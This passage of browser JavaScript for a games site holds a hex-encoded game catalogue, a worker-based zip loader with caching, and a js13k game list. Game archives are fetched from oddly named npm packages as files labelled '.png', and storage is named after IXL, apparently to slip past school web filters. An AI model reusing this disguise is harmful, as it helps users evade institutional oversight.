D0A202020202272756E2E68746D6C223A202252756E222C0D0A20202020226461646973682E68746D6C223A2022446164697368222C0D0A2020202022646561746872756E33442E68746D6C223A202244656174682052756E203344222C0D0A202020202272756E322E68746D6C223A202252756E2032222C0D0A2020202022646164697368332E68746D6C223A20224461646973682033222C0D0A20202020226475636B6C696E6773696F2E68746D6C223A20224475636B6C696E67732E696F222C0D0A0D0A20202020226372617A79636172732E68746D6C223A20224372617A792043617273222C0D0A202020202277726573746C6562726F732E68746D6C223A202257726573746C652042726F73222C0D0A2020202022736C6F706532706C617965722E68746D6C223A2022536C6F7065203220506C61796572222C0D0A2020202022637574746865726F70652E68746D6C223A20224375742074686520526F7065222C0D0A0D0A2020202022726167646F6C6C736F636365722E68746D6C223A2022526167646F6C6C20536F63636572222C0D0A2020202022737065656473746172732E68746D6C223A20225370656564205374617273222C0D0A2020202022726167646F6C6C6869742E68746D6C223A2022526167646F6C6C20486974222C0D0A0D0A2020202022666E61662E68746D6C223A2022464E4146222C0D0A2020202022666E6166322E68746D6C223A2022464E41462032222C0D0A0D0A20202020226772616E6E79322E68746D6C223A20224772616E6E792032222C0D0A0D0A20202020227375706572737461726361722E68746D6C223A20225375706572205374617220436172222C0D0A0D0A202020202267656F6D65747279646173686C6974652E68746D6C223A202247656F6D657472792044617368204C697465222C0D0A0D0A202020202266756E6E796D6164726163696E672E68746D6C223A202246756E6E79204D616420526163696E67222C0D0A0D0A20202020226372617A79636174746C6533442E68746D6C223A20224372617A7920436174746C65203344222C0D0A0D0A20202020226D656C6F6E706C617967726F756E642E68746D6C223A20224D656C6F6E20506C617967726F756E64222C0D0A20202020226261736562616C6C62726F732E68746D6C223A20224261736562616C6C2042726F73222C0D0A2020202022776865656C79362E68746D6C223A2022576865656C792036222C0D0A0D0A2020202022666E6166332E68746D6C223A2022464E41462033222C0D0A2020202022646561746863686173652E68746D6C223A20224465617468204368617365222C0D0A0D0A2020202022666E6166342E68746D6C223A2022464E41462034222C0D0A202020202268696768776179747261666669632E68746D6C223A2022486967687761792054726166666963222C0D0A0D0A2020202022776865656C79372E68746D6C223A2022576865656C792037222C0D0A2020202022736C6F7065332E68746D6C223A2022536C6F70652033222C0D0A0D0A20202020223176312E6C6F6C2E68746D6C223A20223176312E4C4F4C222C0D0A2020202022776865656C79342E68746D6C223A2022576865656C792034222C0D0A0D0A20202020226B61727462726F732E68746D6C223A20224B6172742042726F73222C0D0A2020202022776865656C79352E68746D6C223A2022576865656C792035222C0D0A0D0A20202020227461626C6574656E6E6973776F726C64746F75722E68746D6C223A20225461626C652054656E6E697320576F726C6420546F7572222C0D0A2020202022636C6173686F6676696B696E67732E68746D6C223A2022436C617368206F662056696B696E6773222C0D0A2020202022737461636B747269732E68746D6C223A2022537461636B74726973222C0D0A202020202263686F7070796F72632E68746D6C223A202243686F707079204F7263222C0D0A2020202022666F6F7462616C6C6C6567656E64732E68746D6C223A2022466F6F7462616C6C204C6567656E6473222C0D0A2020202022626C756D6769726F636B65742E68746D6C223A2022426C756D676920526F636B6574222C0D0A202020202268616E676572322E68746D6C223A202248616E6765722032222C0D0A2020202022676F6F676C656261736562616C6C2E68746D6C223A2022476F6F676C65204261736562616C6C222C0D0A20202020227A6F6D626965727573682E68746D6C223A20225A6F6D6269652052757368222C0D0A2020202022747269766961637261636B2E68746D6C223A202254726976696120437261636B222C0D0A20202020223230343863757063616B65732E68746D6C223A2022323034382043757063616B6573222C0D0A20202020226E6F6F626D696E65722E68746D6C223A20224E6F6F62204D696E6572222C0D0A2020202022776865656C696562696B652E68746D6C223A2022576865656C69652042696B65222C0D0A202020202269646C65627265616B6F75742E68746D6C223A202249646C6520427265616B6F7574222C0D0A202020202264726177636C696D6265722E68746D6C223A20224472617720436C696D626572222C0D0A20202020226765746F6E746F702E68746D6C223A2022476574206F6E20546F70222C0D0A20202020226A6F686E6E79747269676765722E68746D6C223A20224A6F686E6E792054726967676572222C0D0A2020202022706978656C737065656472756E2E68746D6C223A2022506978656C20537065656472756E222C0D0A2020202022646F6F646C656A756D702E68746D6C223A2022446F6F646C65204A756D70222C0D0A2020202022776F72646C65756E6C696D697465642E68746D6C223A2022576F72646C6520556E6C696D69746564222C0D0A20202020226F70706F736974656461792E68746D6C223A20224F70706F7369746520446179222C0D0A20202020227370616365626172636C69636B65722E68746D6C223A2022537061636562617220436C69636B6572222C0D0A2020202022776865656C79382E68746D6C223A2022576865656C792038222C0D0A2020202022626164696365637265616D322E68746D6C223A2022426164204963652D437265616D2032222C0D0A0D0A2020202022706F6F7262756E6E792E68746D6C223A2022506F6F722042756E6E79222C0D0A202020202269726F6E736E6F75742E68746D6C223A202249726F6E20536E6F7574222C0D0A20202020226D6F746F78336D73706F6F6B796C616E642E68746D6C223A20224D6F746F2058334D2053706F6F6B79204C616E64222C0D0A2020202022706C6F6E6B792E68746D6C223A2022506C6F6E6B79222C0D0A20202020226D6F746F78336D706F6F6C70617274792E68746D6C223A20224D6F746F2058334D20506F6F6C205061727479222C0D0A2020202022626164696365637265616D332E68746D6C223A2022426164204963652D437265616D2033222C0D0A2020202022626C756D67697261636572732E68746D6C223A2022426C756D676920526163657273222C0D0A20202020226D65726765726F756E647261636572732E68746D6C223A20224D6572676520526F756E6420526163657273222C0D0A2020202022726574726F686967687761792E68746D6C223A2022526574726F2048696768776179222C0D0A2020202022737469636B61726368657273626174746C652E68746D6C223A2022537469636B204172636865727320426174746C65222C0D0A20202020226D6F746F78336D77696E7465722E68746D6C223A20224D6F746F2058334D2057696E746572222C0D0A2020202022737469636B666967687465722E68746D6C223A2022537469636B2046696768746572222C0D0A0D0A2020202022626164706172656E74696E672E68746D6C223A202242616420506172656E74696E67222C0D0A0D0A20202020226D6164616C696E7374756E7463617273322E68746D6C223A20224D6164616C696E205374756E7420436172732032222C0D0A2020202022656767796361722E68746D6C223A20224567677920436172222C0D0A0D0A20202020223862616C6C636C61737369632E68746D6C223A2022382042616C6C20436C6173736963222C0D0A20202020227468697369737468656F6E6C796C6576656C2E68746D6C223A20225468697320497320746865204F6E6C79204C6576656C222C0D0A2020202022737469636B6D657267652E68746D6C223A2022537469636B204D65726765222C0D0A2020202022737061636569736B65792E68746D6C223A20225370616365204973204B6579222C0D0A2020202022667265657269646572332E68746D6C223A2022467265652052696465722033222C0D0A20202020226261736B657462616C6C6C6567656E64732E68746D6C223A20224261736B657462616C6C204C6567656E6473222C0D0A2020202022666C6F6F6472756E6E6572322E68746D6C223A2022466C6F6F642052756E6E65722032222C0D0A0D0A2020202022737570657262696B657468656368616D70696F6E2E68746D6C223A202253757065722042696B6520746865204368616D70696F6E222C0D0A20202020226B617261746562726F732E68746D6C223A20224B61726174652042726F73222C0D0A0D0A2020202022706170617377696E67657269612E68746D6C223A20225061706127732057696E6765726961222C0D0A2020202022736C6F77726F6164732E68746D6C223A2022536C6F7720526F616473222C0D0A2020202022706170617370616E63616B657269612E68746D6C223A20225061706127732050616E63616B65726961222C0D0A2020202022706170617362757267657269612E68746D6C223A2022506170612773204275726765726961222C0D0A0D0A202020202276657878336D2E68746D6C223A20225665782058334D222C0D0A2020202022737061636569736B6579322E68746D6C223A20225370616365204973204B65792032222C0D0A20202020227468697369737468656F6E6C796C6576656C746F6F2E68746D6C223A20225468697320497320746865204F6E6C79204C6576656C20546F6F222C0D0A202020202276657878336D322E68746D6C223A20225665782058334D2032222C0D0A20202020226C6561726E746F666C7969646C652E68746D6C223A20224C6561726E20746F20466C792049646C65222C0D0A202020202268656C69786A756D702E68746D6C223A202248656C6978204A756D70222C0D0A0D0A202020202263617264726177696E672E68746D6C223A20224361722044726177696E67222C0D0A20202020226561726E746F646965322E68746D6C223A20224561726E20746F204469652032222C0D0A202020202267756573737468656972616E737765722E68746D6C223A2022477565737320546865697220416E73776572222C0D0A20202020226561726E746F6469652E68746D6C223A20224561726E20746F20446965222C0D0A0D0A2020202022616E677279626972647373686F77646F776E2E68746D6C223A2022416E6772792042697264732053686F77646F776E222C0D0A20202020226F766F3364696D656E73696F6E732E68746D6C223A20224F764F20332044696D656E73696F6E73222C0D0A0D0A20202020223344666C6967687473696D756C61746F722E68746D6C223A2022334420466C696768742053696D756C61746F72222C0D0A20202020226372617A796D6F746F726379636C652E68746D6C223A20224372617A79204D6F746F726379636C65222C0D0A0D0A202020202270617061736368656573657269612E68746D6C223A202250617061277320436865657365726961222C0D0A20202020227061706173646F6E7574657269612E68746D6C223A202250617061277320446F6E757465726961222C0D0A2020202022706170617363757063616B657269612E68746D6C223A20225061706127732043757063616B65726961222C0D0A0D0A2020202022706170617373636F6F70657269612E68746D6C223A20225061706127732053636F6F7065726961222C0D0A2020202022706170617373757368697269612E68746D6C223A2022506170612773205375736869726961222C0D0A0D0A2020202022626F776D6173746572732E68746D6C223A2022426F77204D617374657273222C0D0A20202020226372617A7963726173686C616E64696E672E68746D6C223A20224372617A79204372617368204C616E64696E67222C0D0A0D0A202020202273686F72746C6966652E68746D6C223A202253686F7274204C696665222C0D0A2020202022746865696D706F737369626C657175697A322E68746D6C223A202254686520496D706F737369626C65205175697A2032222C0D0A2020202022746865696D706F737369626C657175697A2E68746D6C223A202254686520496D706F737369626C65205175697A222C0D0A0D0A202020202231306D696E7574657374696C6C6461776E2E68746D6C223A20223130204D696E757465732054696C6C204461776E222C0D0A20202020227375706572686F742E68746D6C223A20225375706572686F74222C0D0A0D0A2020202022706170617362616B657269612E68746D6C223A20225061706127732042616B65726961222C0D0A2020202022706170617370617374617269612E68746D6C223A2022506170612773205061737461726961222C0D0A20202020227061706173686F74646F6767657269612E68746D6C223A202250617061277320486F7420446F676765726961222C0D0A0D0A2020202022666C6F6F6472756E6E6572342E68746D6C223A2022466C6F6F642052756E6E65722034222C0D0A2020202022766578342E68746D6C223A20225665782034222C0D0A20202020226361707962617261636C69636B65722E68746D6C223A2022436170796261726120436C69636B6572222C0D0A2020202022666C6F6F6472756E6E6572332E68746D6C223A2022466C6F6F642052756E6E65722033222C0D0A20202020226561676C65726964652E68746D6C223A20224561676C652052696465222C0D0A0D0A2020202022636C65616E7570696F2E68746D6C223A2022436C65616E75702E696F222C0D0A2020202022746170726F61642E68746D6C223A202254617020526F6164222C0D0A0D0A2020202022676C616469686F70706572732E68746D6C223A2022476C61646920486F7070657273222C0D0A2020202022686F766572726163657264726976652E68746D6C223A2022486F766572205261636572204472697665222C0D0A0D0A20202020227761727468656B6E69676874732E68746D6C223A202257617220746865204B6E6967687473222C0D0A202020202264656D6F6C6974696F6E64657262796372617368726163696E672E68746D6C223A202244656D6F6C6974696F6E20446572627920437261736820526163696E67222C0D0A0D0A20202020226261636B726F6F6D732E68746D6C223A20224261636B726F6F6D73222C0D0A2020202022706C616E747376737A6F6D626965732E68746D6C223A2022506C616E74732076732E205A6F6D62696573222C0D0A20202020226361726B696E676172656E612E68746D6C223A2022436172204B696E67204172656E61222C0D0A0D0A202020202273757065726C6971756964736F636365722E68746D6C223A20225375706572204C697175696420536F63636572222C0D0A20202020226475636B6C696665352E68746D6C223A20224475636B204C6966652035222C0D0A202020202274686579617265636F6D696E672E68746D6C223A2022546865792041726520436F6D696E67222C0D0A0D0A202020202267656F6D6574727976696265732E68746D6C223A202247656F6D65747279205669626573222C0D0A2020202022736E6F7762616C6C696F2E68746D6C223A2022536E6F7762616C6C2E696F220D0A7D");

  
const optionsDiv = document.getElementById("options");
const countDiv = document.getElementById("button-count");
const storageDiv = document.getElementById("storage-count");
const startBtn = document.getElementById("start-btn");
const wait = document.getElementById("wait");
const divcontainer = document.getElementById('button-container');
const fileInput = document.getElementById("fileInput");
const fileInputLabel = document.getElementById("fileInputLabel")
const coverDiv = document.getElementById("cover-container");
const savedDivcontainer = document.getElementById("saved-button-container");
const savedFilesAction = document.getElementById("saved-files-action");
const collectionFilesAction = document.getElementById("collection-files-action");
const loadingG = document.getElementById("loading-g");
const menu = document.getElementById('custom-menu');
const backButton = document.getElementById("back-button");
const fullscreenButton = document.getElementById("fullscreen-button");
const refreshButton = document.getElementById("refresh-button");
const topBar = document.getElementById("top-bar-g");
const importContainer = document.getElementById("import-container");
const importFilesAction = document.getElementById("import-files-action");
const importDivcontainer = document.getElementById("import-button-container");
const settingsContainer = document.getElementById("settings-container");
const settingsAction = document.getElementById("settings-action");
const newTabCheckbox = document.getElementById("new-tab-checkbox");
const saveButton= document.getElementById("savebtn")
const deleteButton = document.getElementById("deletebtn");
const blacklistButton = document.getElementById("blacklistbtn");
const autoSaveCheckbox = document.getElementById("auto-save-checkbox");
const downloadButton = document.getElementById("download-button");
const savedContainer = document.getElementById("saved-container");
const deleteAllSaves = document.getElementById("delete-all-saves");

const fileBlacklistDiv = document.getElementById("blacklist-div")

const tempFileCheckbox = document.getElementById("tempfile");
const tempFileCheckboxLabel = document.getElementById("tempfilelabel");


/* v1.4: newly discovered zips in the CDN buckets */
gv2["getaway-shootout.htm"] = "jQ44.png";
gv2["openTTD.html"] = "ljJP.png";
urlsv2.push("https://cdn.jsdelivr.net/npm/light-bulb-socks/jQ44.png",
	"https://cdn.jsdelivr.net/npm/phone-mice-tv/ljJP.png");
try { g_Names["getaway-shootout.htm"] = "Getaway Shootout"; } catch (e) {}
try { g_Names["openTTD.html"] = "OpenTTD"; } catch (e) {}
try { g_Names["evil-glitch.html"] = "Evil Glitch"; } catch (e) {}
try { g_Names["pac-man.html"] = "Pac-Man"; } catch (e) {}
try { g_Names["spacebar-clicker.html"] = "Spacebar Clicker"; } catch (e) {}


const g_Values = versionURL === 2 ? Object.keys(gv2).flat().sort((a, b) => a.localeCompare(b)) : Object.values(g).flat().sort((a, b) => a.localeCompare(b));





var frameDB = false;

var clickedFile = null;

var coversOn = true;

var blobWi;

var coverMap = new Map();

var tempFilesAllowed = true;
var defaultFiles = [];

const dbName = "fastIXLStorage";
const storeName = "files";
let db;

var totalStorage = 0;


var testUrl = null;
let usedU = [];


/* ================= fast-load layer v1.3 =================
   1) zip inflate moved to a Web Worker using the browser's native
      DecompressionStream -> main thread never blocks, zero jank
   2) game zips persisted in the Cache API -> repeat opens need
      no network at all
   3) hover / touch prefetch + recent-games prefetch in idle time
      -> the game is usually downloaded + unzipped before the click
   4) cover mirrors raced in parallel (winner aborts the losers)
      instead of tried one-by-one
   Falls back to the original JSZip path when a browser lacks
   Worker / DecompressionStream / Cache API, so old browsers keep
   working exactly as before. */
const FAST = (function () {
	const memZip = new Map();      /* url -> ArrayBuffer (this session) */
	const gameCache = new Map();   /* zip name -> Map(base name -> Blob) */
	const pendingBuf = new Map();  /* url -> Promise<ArrayBuffer|null> */
	const pendingGame = new Map(); /* zip name -> Promise */
	let worker = null, workerSeq = 0;
	const workerJobs = new Map();
	let canNative = false;
	try { new DecompressionStream("deflate-raw"); canNative = true; } catch (e) {}
	const hasCaches = (typeof caches !== "undefined") && caches.open;
	/* synthetic http key for the covers zip: valid for the Cache API on every origin
	   (incl. file:// and blob:), and never collides with a real fetch */
	const COVERS_KEY = "https://fixl.local/covers-v5";
	const idle = window.requestIdleCallback
		? (fn) => requestIdleCallback(fn, { timeout: 400 })
		: (fn) => setTimeout(fn, 16);

	const WORKER_SRC = [
		"async function readZip(buf){",
		"  var u8=new Uint8Array(buf), dv=new DataView(buf);",
		"  var e=-1, stop=Math.max(0,u8.length-22-65535);",
		"  for(var i=u8.length-22;i>=stop;i--){",
		"    if(u8[i]===0x50&&u8[i+1]===0x4b&&u8[i+2]===0x05&&u8[i+3]===0x06){e=i;break;}",
		"  }",
		"  if(e<0) throw new Error('no eocd');",
		"  var cnt=dv.getUint16(e+10,true), cdOff=dv.getUint32(e+16,true);",
		"  if(cnt===0xffff||cdOff===0xffffffff){",
		"    var z=-1;",
		"    for(var j=e-20;j>=0;j--){",
		"      if(u8[j]===0x50&&u8[j+1]===0x4b&&u8[j+2]===0x06&&u8[j+3]===0x07){z=j;break;}",
		"    }",
		"    if(z<0) throw new Error('zip64');",
		"    cnt=Number(dv.getBigUint64(z+32,true)); cdOff=Number(dv.getBigUint64(z+48,true));",
		"  }",
		"  var files=[], p=cdOff, td=new TextDecoder();",
		"  for(var k=0;k<cnt;k++){",
		"    if(dv.getUint32(p,true)!==0x02014b50) throw new Error('bad cd');",
		"    var method=dv.getUint16(p+10,true), csize=dv.getUint32(p+20,true);",
		"    var nlen=dv.getUint16(p+28,true), elen=dv.getUint16(p+30,true), clen=dv.getUint16(p+32,true);",
		"    var lho=dv.getUint32(p+42,true);",
		"    var name=td.decode(u8.subarray(p+46,p+46+nlen));",
		"    if(name.slice(-1)!=='/') files.push({name:name,method:method,csize:csize,lho:lho});",
		"    p+=46+nlen+elen+clen;",
		"  }",
		"  var out=[],trans=[];",
		"  for(var q=0;q<files.length;q++){",
		"    var fl=files[q];",
		"    if(dv.getUint32(fl.lho,true)!==0x04034b50) throw new Error('bad local header');",
		"    var start=fl.lho+30+dv.getUint16(fl.lho+26,true)+dv.getUint16(fl.lho+28,true);",
		"    var raw=buf.slice(start,start+fl.csize);",
		"    if(fl.method===0){ out.push({name:fl.name,data:raw}); trans.push(raw); }",
		"    else if(fl.method===8){",
		"      var st=new Blob([raw]).stream().pipeThrough(new DecompressionStream('deflate-raw'));",
		"      var ab=await new Response(st).arrayBuffer();",
		"      out.push({name:fl.name,data:ab}); trans.push(ab);",
		"    } else throw new Error('method '+fl.method);",
		"  }",
		"  return {out:out,trans:trans};",
		"}",
		"self.onmessage=async function(ev){",
		"  try{ var r=await readZip(ev.data.d); self.postMessage({id:ev.data.id,ok:true,files:r.out},r.trans); }",
		"  catch(err){ self.postMessage({id:ev.data.id,ok:false,err:String(err&&err.message||err)}); }",
		"};"
	].join("\n");

	function getWorker(){
		if (worker) return worker;
		if (!canNative || typeof Worker === "undefined") return null;
		try {
			worker = new Worker(URL.createObjectURL(new Blob([WORKER_SRC], { type: "text/javascript" })));
			worker.onmessage = function (ev){
				var job = workerJobs.get(ev.data.id);
				if (!job) return;
				workerJobs.delete(ev.data.id);
				if (ev.data.ok) job[0](ev.data.files);
				else job[1](new Error(ev.data.err));
			};
			worker.onerror = function (){
				workerJobs.forEach(function (job){ job[1](new Error("worker crashed")); });
				workerJobs.clear();
				try { worker.terminate(); } catch (e) {}
				worker = null;
			};
		} catch (e) { worker = null; }
		return worker;
	}

	function unzipWorker(buf){
		return new Promise(function (resolve, reject){
			var w = getWorker();
			if (!w) { reject(new Error("no worker")); return; }
			var id = ++workerSeq;
			workerJobs.set(id, [resolve, reject]);
			w.postMessage({ d: buf, id: id }); /* clone: the buffer stays usable on the main thread */
		});
	}

	async function unzipHtmls(buf){
		try {
			var w = getWorker();
			if (w){
				var files = await unzipWorker(buf);
				var m = new Map();
				for (var i = 0; i < files.length; i++){
					var nm = files[i].name, lower = nm.toLowerCase();
					if (lower.endsWith(".html") || lower.endsWith(".htm"))
						m.set(nm.split("/").pop(), new Blob([files[i].data], { type: "text/html" }));
				}
				return m;
			}
		} catch (e) {}
		/* fallback: original JSZip path (old browsers) */
		var zip = await JSZip.loadAsync(buf);
		var names = Object.keys(zip.files).filter(function (n){
			var l = n.toLowerCase();
			return l.endsWith(".html") || l.endsWith(".htm");
		});
		var m2 = new Map();
		for (var j = 0; j < names.length; j++)
			m2.set(names[j].split("/").pop(), await zip.files[names[j]].async("blob"));
		return m2;
	}

	async function unzipAll(buf){
		try {
			var w = getWorker();
			if (w) return await unzipWorker(buf);
		} catch (e) {}
		var zip = await JSZip.loadAsync(buf);
		var out = [];
		var names = Object.keys(zip.files);
		for (var i = 0; i < names.length; i++){
			if (names[i].slice(-1) === "/") continue;
			out.push({ name: names[i], data: await zip.files[names[i]].async("arraybuffer") });
		}
		return out;
	}

	async function cacheGet(url){
		if (memZip.has(url)) return memZip.get(url);
		if (hasCaches){
			try {
				var c = await caches.open("fixl-fast-v1");
				var r = await c.match(url);
				if (r){
					var b = await r.arrayBuffer();
					memZip.set(url, b);
					return b;
				}
			} catch (e) {}
		}
		return null;
	}

	async function cachePut(url, buf){
		memZip.set(url, buf);
		if (hasCaches){
			try {
				var c = await caches.open("fixl-fast-v1");
				await c.put(url, new Response(buf)); /* awaited so rejections are caught */
			} catch (e) {}
		}
	}

	async function fetchBuffer(url){
		var hit = await cacheGet(url);
		if (hit) return hit;
		if (pendingBuf.has(url)) return pendingBuf.get(url);
		var job = (async function (){
			try {
				var response = await fetch(url);
				if (!response.ok) return null;
				var buf = await response.arrayBuffer();
				await cachePut(url, buf);
				return buf;
			} catch (e) { return null; }
			finally { pendingBuf.delete(url); }
		})();
		pendingBuf.set(url, job);
		return job;
	}

	function buildGameUrl(x){
		try {
			if (!f || !f.length || !testUrl) return null;
			var u = f.filter(function (v){ return v.includes(x); }).join("");
			if (!u) return null;
			var bucket = u.split("/").at(-2);
			if (!bucket) return null;
			return testUrl.replace("{BUCKET}", bucket) + x;
		} catch (e) { return null; }
	}

	async function ensureGame(x, u){
		if (gameCache.has(x)) return gameCache.get(x);
		var buf = await fetchBuffer(u);
		if (buf === null) return null;   /* network failure only */
		var m = await unzipHtmls(buf);   /* throws on corrupt zip, like before */
		gameCache.set(x, m);
		return m;
	}

	function prefetch(x){
		if (gameCache.has(x) || pendingGame.has(x)) return;
		var u = buildGameUrl(x);
		if (!u) return;
		var job = ensureGame(x, u).catch(function (){}).finally(function (){ pendingGame.delete(x); });
		pendingGame.set(x, job);
	}

	var RECENT_KEY = "fixl-recents";
	function pushRecent(x){
		try {
			var r = JSON.parse(localStorage.getItem(RECENT_KEY) || "[]");
			r = [x].concat(r.filter(function (v){ return v !== x; })).slice(0, 5);
			localStorage.setItem(RECENT_KEY, JSON.stringify(r));
		} catch (e) {}
	}

	function prefetchRecents(){
		try {
			var r = JSON.parse(localStorage.getItem(RECENT_KEY) || "[]");
			for (var i = 0; i < Math.min(3, r.length); i++)
				(function (x, delay){ setTimeout(function (){ prefetch(x); }, delay); })(r[i], 2000 + i * 1500);
		} catch (e) {}
	}

	return {
		unzipWorker: unzipWorker,
		unzipHtmls: unzipHtmls,
		unzipAll: unzipAll,
		fetchBuffer: fetchBuffer,
		cacheGet: cacheGet,
		cachePut: cachePut,
		COVERS_KEY: COVERS_KEY,
		ensureGame: ensureGame,
		prefetch: prefetch,
		pushRecent: pushRecent,
		prefetchRecents: prefetchRecents,
		idle: idle,
		canWorker: function (){ return !!getWorker(); }
	};
})();


if (window.location.href.startsWith("blob:")) showMessage("Some files won't work/save in blob:", "warning");

var autoSaveOn = false;
autoSaveCheckbox.addEventListener("change", function(e){
	if (e.target.checked){
		autoSaveOn = true;
		
	}
	else {
		autoSaveOn = false;
	}
});

try {
	let data = localStorage.getItem("auto-save-u");
	if (data){
		if (data === "true"){
			autoSaveCheckbox.checked = true;
			autoSaveCheckbox.dispatchEvent(new Event('change', {
				bubbles: true
			}));
		}
		else {
			autoSaveCheckbox.checked = false;
			autoSaveCheckbox.dispatchEvent(new Event('change', {
				bubbles: true
			}));
		}
	}
	
	

} catch {};

try {
	let data = localStorage.getItem("temp-u");
	if (data){
		if (data === "true"){
			tempFileCheckbox.checked = true;
			tempFileCheckbox.dispatchEvent(new Event('change', {
				bubbles: true
			}));
		}
		else {
			tempFileCheckbox.checked = false;
			tempFileCheckbox.dispatchEvent(new Event('change', {
				bubbles: true
			}));
		}
	}
	
	

} catch {};



/* ================= v1.4: big catalog + classroom-style UI =================
   354 CDN games + 2799 open js13kgames.com jam games + your own.
   Tiles are created in idle batches, screenshots lazy-load on visibility,
   zips are fetched through the v1.3 fast layer (Cache API + worker unzip). */

const JS13K_PACK = "earth-destroyer\x1fEarth Destroyer\x1f2012\x1ecatch13\x1fCatch13\x1f2012\x1eshoot-those-spaceships\x1fShoot Those Spaceships\x1f2012\x1eswarm\x1fSwarm\x1f2012\x1esnake\x1fSnake\x1f2012\x1evoxel-shooter\x1fVoxel Shooter\x1f2012\x1epocketrocket\x1fPocketRocket\x1f2012\x1erotogamesq\x1fROTOGAMEsq\x1f2012\x1egalaxy-trip\x1fGalaxy Trip\x1f2012\x1emindless\x1fMindless\x1f2012\x1etower-defense-13\x1ftower-defense-13\x1f2012\x1etimber-terry\x1fTimber Terry\x1f2012\x1egloopy\x1fGloopy\x1f2012\x1esimland\x1fSimLand\x1f2012\x1eat-sea\x1fAt Sea\x1f2012\x1espastic\x1fSpastic\x1f2012\x1ehum\x1fHum\x1f2012\x1espiro\x1fSpiro\x1f2012\x1etrashem\x1fTRASHem\x1f2012\x1echem-fight\x1fChem Fight\x1f2012\x1ementat\x1fMentat\x1f2012\x1elucky-13\x1fLucky 13\x1f2012\x1esimons-13\x1fSimons 13\x1f2012\x1eshapeblocks\x1fShapeBlocks\x1f2012\x1etumble-fish\x1fTumble Fish\x1f2012\x1eballarena-2013k\x1fBallarena 2013k\x1f2012\x1eorbizoid\x1forbizoid\x1f2012\x1ehammerhead\x1fHammerhead\x1f2012\x1euxu\x1fUXU\x1f2012\x1e13-bricks\x1f13 Bricks\x1f2012\x1eyarly\x1fYARLY!\x1f2012\x1eblobrising\x1fBlobRising\x1f2012\x1ecubes\x1fCUBES\x1f2012\x1erectangular-13k\x1fRectangular 13K\x1f2012\x1ehoop\x1fHoop\x1f2012\x1e13th-of-fame\x1f13th oF fAmE\x1f2012\x1ethe-sucker\x1fThe Sucker\x1f2012\x1efreebird\x1fFreebird\x1f2012\x1esorades-13k\x1fSORADES 13K\x1f2012\x1ecanon-defense\x1fCanon Defense\x1f2012\x1eforest-racer\x1fForest Racer\x1f2012\x1e70-seconds-of-terror\x1f70 seconds of terror\x1f2012\x1e13-tanks\x1f13 Tanks\x1f2012\x1esum-13\x1fSum 13\x1f2012\x1easdf\x1fasdf\x1f2012\x1eshpere\x1fsHpere\x1f2012\x1espacepi\x1fSpacePi\x1f2012\x1epoker-dice-13\x1fPoker Dice 13\x1f2012\x1ebombjs\x1fBomb.js\x1f2012\x1ejohnny-smiter-13th-knight\x1fJohnny Smiter: 13th Knight\x1f2012\x1ecubi\x1fCubi\x1f2012\x1epixels-from-outerspace\x1fPixels from outerspace\x1f2012\x1elabyrinth\x1fLabyrinth\x1f2012\x1eimage-puzzle\x1fImage puzzle\x1f2012\x1eswift\x1fSwift\x1f2012\x1e9-colored-game\x1f9 Colored Game\x1f2012\x1ekroog\x1fKROOG\x1f2012\x1ehold-the-cloud\x1fHold the Cloud\x1f2012\x1ethirteen-destroyer\x1fThirteen Destroyer\x1f2012\x1eagent-xiii\x1fAgent XIII\x1f2012\x1elock-puzzle\x1fLock Puzzle\x1f2012\x1eninja-tracking\x1fNinja Tracking\x1f2012\x1enigos-cave\x1fNigo's Cave\x1f2013\x1ethe-fly\x1fThe Fly\x1f2013\x1ebad-luck-brian\x1fBad Luck Brian\x1f2013\x1efill-in-4\x1fFill in 4\x1f2013\x1esciara-of-colors\x1fSciara of Colors\x1f2013\x1egreen-orb\x1fGreen Orb\x1f2013\x1ebad-depot\x1fBad Depot\x1f2013\x1eunder-the-crypt\x1fUnder the Crypt\x1f2013\x1ejust-your-luck-casino\x1fJust Your Luck Casino\x1f2013\x1eplease-play-again\x1fPlease Play Again\x1f2013\x1ebreakaway\x1fbreakaway\x1f2013\x1elucky-seeds\x1fLucky Seeds\x1f2013\x1etraffic\x1fTraffic\x1f2013\x1ekazukis-escape\x1fKazuki's escape\x1f2013\x1elife-of-blobb\x1fLife of Blobb\x1f2013\x1emirror-delivery\x1fMirror Delivery\x1f2013\x1esnap-crack\x1fSnap Crack\x1f2013\x1ecritter-defense\x1fCritter Defense\x1f2013\x1esenshi\x1f戦士 - Senshi\x1f2013\x1erogueluck\x1fRogueluck\x1f2013\x1ethe-almighty-evil\x1fThe Almighty Evil\x1f2013\x1elucky-streak\x1fLucky Streak\x1f2013\x1echasing-lights\x1fChasing Lights\x1f2013\x1eorigin\x1fOrigin\x1f2013\x1ebfly\x1fbFly\x1f2013\x1emorsermann\x1fMörsermann\x1f2013\x1ewrecked-sailors\x1fWrecked Sailors\x1f2013\x1ejunojs\x1fJunoJS\x1f2013\x1ethe-bad-luck-square\x1fThe Bad Luck Square\x1f2013\x1eangry-boars\x1fAngry Boars\x1f2013\x1ebouncing-button\x1fBouncing Button\x1f2013\x1estaccato\x1fStaccato\x1f2013\x1eworld-is-falling\x1fWorld is Falling\x1f2013\x1etimelapse\x1fTimelapse\x1f2013\x1epixel-copter\x1fpixel-copter\x1f2013\x1ethe-pirates-of-the-wind\x1fThe Pirates of the Wind\x1f2013\x1erunrun-rabbit\x1fRunRun Rabbit\x1f2013\x1egeometriko\x1fGeometriko\x1f2013\x1elightless\x1flightless\x1f2013\x1eblack-cat-lucky-hunter\x1fBlack Cat Lucky Hunter\x1f2013\x1edodger\x1fDodger\x1f2013\x1edodos-escaping-from-extinction\x1fDodos — Escaping from Extinction\x1f2013\x1etsvett\x1fTSVETT\x1f2013\x1eherogame\x1fHeroGame\x1f2013\x1eglowbougs\x1fGlowbougs\x1f2013\x1eameb\x1fAmeb\x1f2013\x1emilehigh\x1fMileHigh\x1f2013\x1ealien-disposal-crew\x1fALIEN DISPOSAL CREW\x1f2013\x1esuper-peasant\x1fSuper Peasant\x1f2013\x1emee-ooowwww\x1fMEE-OOOWWWW!\x1f2013\x1esimple-shooter\x1fSimple Shooter\x1f2013\x1eachluophobia\x1fAchluophobia\x1f2013\x1eball-madness\x1fBall Madness\x1f2013\x1efloor-thirteen\x1fFloor Thirteen\x1f2013\x1ebrave-hero-adventure\x1fBrave Hero Adventure\x1f2013\x1ehard-vacuum-recon\x1fHard Vacuum: Recon\x1f2013\x1epixel-quest\x1fPixel Quest\x1f2013\x1etimer-madness\x1fTimer Madness\x1f2013\x1eradius-raid\x1fRadius Raid\x1f2013\x1euntitled13\x1funtitled13\x1f2013\x1ethe-unlucky-king\x1fThe Unlucky 